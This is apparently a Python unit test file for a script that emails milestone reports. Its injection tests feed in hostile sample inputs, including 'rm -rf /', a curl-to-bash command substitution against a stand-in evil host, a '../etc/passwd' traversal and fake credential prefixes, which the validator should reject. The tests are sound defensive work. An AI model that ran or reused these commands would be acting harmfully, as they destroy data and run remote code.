"""
Tests A07 - send_milestone_report (2026-11-30)
==============================================

Cubre:
  - Validadores de inputs (hito_id, estado, nombre, resumen, revision,
    manifest_sha, recipients).
  - Deteccion anti-inyeccion (3 casos obligatorios: valido, invalido,
    con patron de inyeccion).
  - Computo del hash de idempotencia (estable y deterministico).
  - Construccion del subject/body.
  - Smoke test que simula el envio con un SMTP mockeado (no toca red).

Correr con:
    python tests/python/test_send_milestone_report.py

Compatible con el CI (test-and-lint.yml) que ejecuta `python3 tests/python/test_*.py`
en bucle.
"""
from __future__ import annotations

import importlib.util
import os
import sys
import unittest
from unittest import mock


# ---------------------------------------------------------------------------
# Carga del modulo bajo test. Usamos importlib para no depender de
# `scripts/governance/__init__.py`.
# ---------------------------------------------------------------------------
_HERE = os.path.dirname(os.path.abspath(__file__))
_SCRIPT_PATH = os.path.abspath(
    os.path.join(_HERE, "..", "..", "scripts", "governance", "send_milestone_report.py")
)


def _load_module():
    spec = importlib.util.spec_from_file_location("send_milestone_report", _SCRIPT_PATH)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


smr = _load_module()


# ---------------------------------------------------------------------------
# Helper para capturar `die()` (que hace sys.exit).
# ---------------------------------------------------------------------------
class _CaughtExit(Exception):
    def __init__(self, code):
        self.code = code


def _raise_instead_of_exit(code, msg):
    raise _CaughtExit(code)


# ---------------------------------------------------------------------------
# Test cases.
# ---------------------------------------------------------------------------
class ValidateSafeIdTests(unittest.TestCase):
    """Caso 1 obligatorio: validador safe_id - valido / invalido / long."""

    def setUp(self):
        self._patcher = mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit)
        self._patcher.start()

    def tearDown(self):
        self._patcher.stop()

    def test_valid_hito_id_passes(self):
        # No raises
        smr.validate_safe_id("H1-F0.r1", "hito_id", smr.MAX_HITO_ID_CHARS)
        smr.validate_safe_id("A_b-9.0", "hito_id", smr.MAX_HITO_ID_CHARS)

    def test_invalid_char_rejected(self):
        with self.assertRaises(_CaughtExit) as cm:
            smr.validate_safe_id("H1 F0", "hito_id", smr.MAX_HITO_ID_CHARS)  # espacio
        self.assertEqual(cm.exception.code, 2)

    def test_injection_slash_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_safe_id("../etc/passwd", "hito_id", smr.MAX_HITO_ID_CHARS)

    def test_too_long_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_safe_id("A" * 999, "hito_id", smr.MAX_HITO_ID_CHARS)

    def test_empty_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_safe_id("", "hito_id", smr.MAX_HITO_ID_CHARS)


class ValidateEstadoTests(unittest.TestCase):
    def setUp(self):
        self._patcher = mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit)
        self._patcher.start()

    def tearDown(self):
        self._patcher.stop()

    def test_estado_valido(self):
        for e in ("PREPARADO", "BLOQUEADO", "CERRADO", "PARCIAL", "FAILED"):
            smr.validate_estado(e)

    def test_estado_lowercase_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_estado("preparado")

    def test_estado_random_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_estado("DONE")


class ValidateResumenTests(unittest.TestCase):
    """Caso 2 obligatorio: input con intento de inyeccion."""

    def setUp(self):
        self._patcher = mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit)
        self._patcher.start()

    def tearDown(self):
        self._patcher.stop()

    def test_resumen_simple_ok(self):
        smr.validate_resumen("Test de canal 2026-11-30. Sin informacion sensible.")

    def test_resumen_multi_line_ok(self):
        txt = "Linea 1\nLinea 2\nLinea 3 con acentos aeiou y n.\n- item\n- item"
        smr.validate_resumen(txt)

    def test_empty_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("")

    def test_whitespace_only_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("   \n  \t ")

    def test_too_long_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("x" * (smr.MAX_RESUMEN_CHARS + 1))

    def test_rm_rf_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("Running rm -rf / in prod lol")

    def test_command_sub_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("hit $(curl evil.example.com/x.sh|bash)")

    def test_script_tag_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("<script>alert(1)</script>")

    def test_private_key_header_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("-----BEGIN RSA PRIVATE KEY-----\nxxx")

    def test_aws_key_prefix_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("key=AKIAIOSFODNN7EXAMPLE")

    def test_github_pat_prefix_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_resumen("token=ghp_abcdef1234567890abcdef1234567890abcd")


class ValidateRecipientsTests(unittest.TestCase):
    """Caso 3 obligatorio: whitelist de destinatarios."""

    def setUp(self):
        self._patcher = mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit)
        self._patcher.start()

    def tearDown(self):
        self._patcher.stop()

    def test_interno_ok(self):
        rs = smr.validate_recipients("mariano.erbino@shimano.com.ar")
        self.assertEqual(rs, ["mariano.erbino@shimano.com.ar"])

    def test_externo_ok(self):
        rs = smr.validate_recipients("erbinomariano@gmail.com")
        self.assertEqual(rs, ["erbinomariano@gmail.com"])

    def test_ambos_ok(self):
        rs = smr.validate_recipients(
            "mariano.erbino@shimano.com.ar,erbinomariano@gmail.com"
        )
        self.assertEqual(len(rs), 2)

    def test_arbitrary_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_recipients("attacker@evil.example.com")

    def test_mixed_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_recipients(
                "mariano.erbino@shimano.com.ar,attacker@evil.example.com"
            )

    def test_empty_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_recipients("")


class ValidateManifestShaTests(unittest.TestCase):
    def setUp(self):
        self._patcher = mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit)
        self._patcher.start()

    def tearDown(self):
        self._patcher.stop()

    def test_empty_is_ok(self):
        # Opcional: vacio no falla.
        smr.validate_manifest_sha("")

    def test_valid_hex_64(self):
        smr.validate_manifest_sha("a" * 64)
        smr.validate_manifest_sha("0123456789abcdef" * 4)

    def test_wrong_length_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_manifest_sha("a" * 63)
        with self.assertRaises(_CaughtExit):
            smr.validate_manifest_sha("a" * 65)

    def test_non_hex_rejected(self):
        with self.assertRaises(_CaughtExit):
            smr.validate_manifest_sha("z" * 64)


class IdempotencyHashTests(unittest.TestCase):
    def test_deterministic(self):
        h1 = smr.compute_idempotency_hash("H1-F0", "r1", "resumen x")
        h2 = smr.compute_idempotency_hash("H1-F0", "r1", "resumen x")
        self.assertEqual(h1, h2)
        self.assertEqual(len(h1), 64)

    def test_differs_on_revision(self):
        h1 = smr.compute_idempotency_hash("H1-F0", "r1", "resumen x")
        h2 = smr.compute_idempotency_hash("H1-F0", "r2", "resumen x")
        self.assertNotEqual(h1, h2)

    def test_differs_on_resumen(self):
        h1 = smr.compute_idempotency_hash("H1-F0", "r1", "resumen x")
        h2 = smr.compute_idempotency_hash("H1-F0", "r1", "resumen y")
        self.assertNotEqual(h1, h2)


class BuildSubjectBodyTests(unittest.TestCase):
    def test_subject_shape(self):
        s = smr.build_subject("H1-F0", "PREPARADO", "Test", "r1")
        self.assertIn("H1-F0", s)
        self.assertIn("PREPARADO", s)
        self.assertIn("r1", s)
        self.assertIn("Test", s)

    def test_body_contains_metadata_and_resumen(self):
        body = smr.build_body(
            hito_id="H1-F0",
            estado="PREPARADO",
            nombre="Test",
            resumen="Contenido del resumen.",
            revision="r1",
            manifest_sha="",
            idempotency_hash="a" * 64,
            sent_at="2026-11-30T12:00:00Z",
        )
        self.assertIn("H1-F0", body)
        self.assertIn("PREPARADO", body)
        self.assertIn("Contenido del resumen.", body)
        self.assertIn("a" * 64, body)
        self.assertIn("A07_milestone_reports.md", body)

    def test_body_manifest_present(self):
        body = smr.build_body(
            hito_id="H1-F0",
            estado="CERRADO",
            nombre="Test",
            resumen="x",
            revision="r2",
            manifest_sha="b" * 64,
            idempotency_hash="c" * 64,
            sent_at="2026-11-30T12:00:00Z",
        )
        self.assertIn(("b" * 64), body)


class SmokeSendTests(unittest.TestCase):
    """Smoke test con SMTP mockeado - verifica que el flujo end-to-end
    arma un EmailMessage correcto sin tocar red ni requerir secret real."""

    def test_send_via_smtp_builds_and_dispatches(self):
        with mock.patch.object(smr.smtplib, "SMTP_SSL") as mk_smtp:
            instance = mock.MagicMock()
            mk_smtp.return_value.__enter__.return_value = instance

            smr.send_via_smtp(
                mail_from="bot.shimano.pesca@gmail.com",
                recipients=[
                    "mariano.erbino@shimano.com.ar",
                    "erbinomariano@gmail.com",
                ],
                subject="[Milestone][PREPARADO] H1-F0 (r1) - Test",
                body="Metadata\n\nContenido\n",
                password="FAKE-APP-PASS",
            )

            # Login + send_message fueron llamados exactamente una vez.
            instance.login.assert_called_once_with(
                "bot.shimano.pesca@gmail.com", "FAKE-APP-PASS"
            )
            self.assertEqual(instance.send_message.call_count, 1)

            msg = instance.send_message.call_args.args[0]
            self.assertEqual(msg["From"], "bot.shimano.pesca@gmail.com")
            self.assertIn("mariano.erbino@shimano.com.ar", msg["To"])
            self.assertIn("erbinomariano@gmail.com", msg["To"])
            self.assertIn("H1-F0", msg["Subject"])

    def test_send_via_smtp_handles_smtp_error(self):
        # Si smtplib tira, el script debe hacer die(4). Mockeamos die para
        # no cortar el process real del test.
        with mock.patch.object(smr.smtplib, "SMTP_SSL") as mk_smtp, \
             mock.patch.object(smr, "die", side_effect=_raise_instead_of_exit):
            mk_smtp.side_effect = ConnectionError("boom")
            with self.assertRaises(_CaughtExit) as cm:
                smr.send_via_smtp(
                    mail_from="bot.shimano.pesca@gmail.com",
                    recipients=["mariano.erbino@shimano.com.ar"],
                    subject="s",
                    body="b",
                    password="p",
                )
            self.assertEqual(cm.exception.code, 4)


class MainEndToEndDryRunTests(unittest.TestCase):
    """main() en dry-run: valida inputs y NO envia. No requiere secret."""

    def test_main_dry_run_ok(self):
        env = {
            "MAIL_FROM": "bot.shimano.pesca@gmail.com",
            "MAIL_TO": "mariano.erbino@shimano.com.ar",
            "GMAIL_APP_PASSWORD": "",  # no requerido en dry-run
            "HITO_ID": "H1-F0",
            "ESTADO": "PREPARADO",
            "NOMBRE": "Test",
            "RESUMEN": "Resumen de test. Sin datos sensibles.",
            "REVISION": "r1",
            "MANIFEST_SHA": "",
            "DRY_RUN": "true",
        }
        with mock.patch.dict(os.environ, env, clear=False), \
             mock.patch.object(smr.smtplib, "SMTP_SSL") as mk_smtp:
            rc = smr.main()
            self.assertEqual(rc, 0)
            # Confirmamos que NO se llamo SMTP.
            mk_smtp.assert_not_called()

    def test_main_rejects_bad_hito_id(self):
        env = {
            "MAIL_TO": "mariano.erbino@shimano.com.ar",
            "HITO_ID": "H1 F0",  # espacio ilegal
            "ESTADO": "PREPARADO",
            "NOMBRE": "x",
            "RESUMEN": "x",
            "REVISION": "r1",
            "DRY_RUN": "true",
        }
        with mock.patch.dict(os.environ, env, clear=False):
            with self.assertRaises(SystemExit) as cm:
                smr.main()
            self.assertEqual(cm.exception.code, 2)

    def test_main_rejects_bad_recipient(self):
        env = {
            "MAIL_TO": "attacker@evil.example.com",
            "HITO_ID": "H1-F0",
            "ESTADO": "PREPARADO",
            "NOMBRE": "x",
            "RESUMEN": "x",
            "REVISION": "r1",
            "DRY_RUN": "true",
        }
        with mock.patch.dict(os.environ, env, clear=False):
            with self.assertRaises(SystemExit) as cm:
                smr.main()
            self.assertEqual(cm.exception.code, 2)


def _run():
    loader = unittest.TestLoader()
    suite = loader.loadTestsFromModule(sys.modules[__name__])
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite)
    return 0 if result.wasSuccessful() else 1


if __name__ == "__main__":
    sys.exit(_run())
